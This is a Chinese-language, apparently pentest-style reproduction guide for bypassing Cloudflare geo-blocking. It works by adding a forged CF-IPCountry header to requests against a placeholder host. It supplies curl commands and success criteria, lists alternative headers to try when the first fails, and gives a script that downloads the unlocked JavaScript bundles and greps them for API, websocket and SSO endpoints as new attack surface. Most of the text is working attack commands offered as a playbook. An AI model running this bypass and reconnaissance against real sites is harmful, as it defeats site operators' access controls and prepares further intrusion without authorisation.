# CF-IPCountry 请求头伪造绕过地理封锁（Cloudflare 边缘 + 源站地域判定）

## 适用面 / 前提
- 目标在 Cloudflare 之后（响应带 cf-ray / cf-cache-status），对境外出口返回**自定义 403 拦截页**（各语种「访问被阻止」页，本例 `<title>Acesso Bloqueado</title>`，146708B）。
- 该 403 来自边缘的 geoip 规则（WAF custom rule 匹配 `ip.geoip.country`），而源站/规则链路并未丢弃客户端自带的同名头。
- 无需账号、Cookie、设备态；只要能落到一个「被封锁国别」的出口即可。
- 本机若有系统代理/fake-ip，**必须 `curl --noproxy '*'`**，否则代理页会造出假 200/假 403，是最常见的误判来源。

## 复现（最小三步）

### 0) 基线：先证明「被地域拦」而不是「端点不存在」
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -sk --http1.1 --noproxy '*' -D base.hdr -o base.bin -A "$UA" \
  'https://<HOST>/<PATH>'
# 期望：HTTP/1.1 403；固定大小的自定义拦截页；响应头含 cf-ray / cf-cache-status
```
判据：403 + 非空自定义页 + CF 头 = 「边缘地域规则拦」，不是 404/端点不存在。

### 1) 仅追加客户端可控国别头
```bash
curl -sk --http1.1 --noproxy '*' -D ok.hdr -o ok.bin -A "$UA" \
  -H 'CF-IPCountry: US' 'https://<HOST>/<PATH>'
# 期望：HTTP/1.1 200，body 为真实应用壳
```
判定为「真绕过」三条缺一不可：
1. 状态码 403 → 200（同一 URL/UA/出口，间隔 3–4s，避免缓存与限速干扰）；
2. `ok.hdr` 中 `cf-cache-status: DYNAMIC`（不是 HIT/MISS 的缓存公开页）；
3. 回包带**源站**会话 cookie（如 `JSESSIONID...`、F5 `BIGipServerpool-...=`），说明请求确实穿透到了源站应用。

### 2) 解锁后从前端 bundle 提取同主机 API 前缀与认证域
```bash
# 取应用壳里引用的 js
grep -oE '/[^"'"'"' ]+\.js' ok.bin | sort -u > js.list
while read -r js; do
  curl -sk --http1.1 --noproxy '*' -H 'CF-IPCountry: US' "https://<HOST>$js" \
    -o "js_$(basename "$js")"
done < js.list

# 同主机 API / websocket 前缀
grep -ohE '(/[a-z0-9._-]+-(api|websockets?))' js_*.js | sort -u
# 认证/SSO 域名
grep -ohE 'https://[a-z0-9.-]+/(auth|cas|sso|token)[a-z/_-]*' js_*.js | sort -u
```

## 判据 & 常见失败原因
| 现象 | 结论 |
|---|---|
| 无头 403 + 有头 200 + DYNAMIC + 源站 cookie | 成立（地理控制失效） |
| 有头 200，但 `cf-cache-status: HIT` / 内容是通用页 | 只是 CDN 缓存，**不算**绕过 |
| 加头无变化，仍 403 | 试其它允许国别（BR/GB…）；或规则读的是 `X-Forwarded-For`/`True-Client-IP`/自定义 `X-Country`，换/叠加头名 |
| 加头后 520 / 000 / 连接重置 | CF→源站失败或上游拦，属**非生效面**，不可算成功 |
| 走代理时两态都 200 且内容像代理页 | 未加 `--noproxy '*'`，全部结果作废 |

## 影响边界（别夸大）
本例仅解锁**前端与静态资源层**，未取得任何业务数据或凭据，故定 medium；价值在于把「境外完全不可见」的资产变成可见攻击面（暴露同主机 `/xxx-api`、`/xxx-websockets` 前缀与认证域名），后续仍需逐个验证这些 API 自身的鉴权。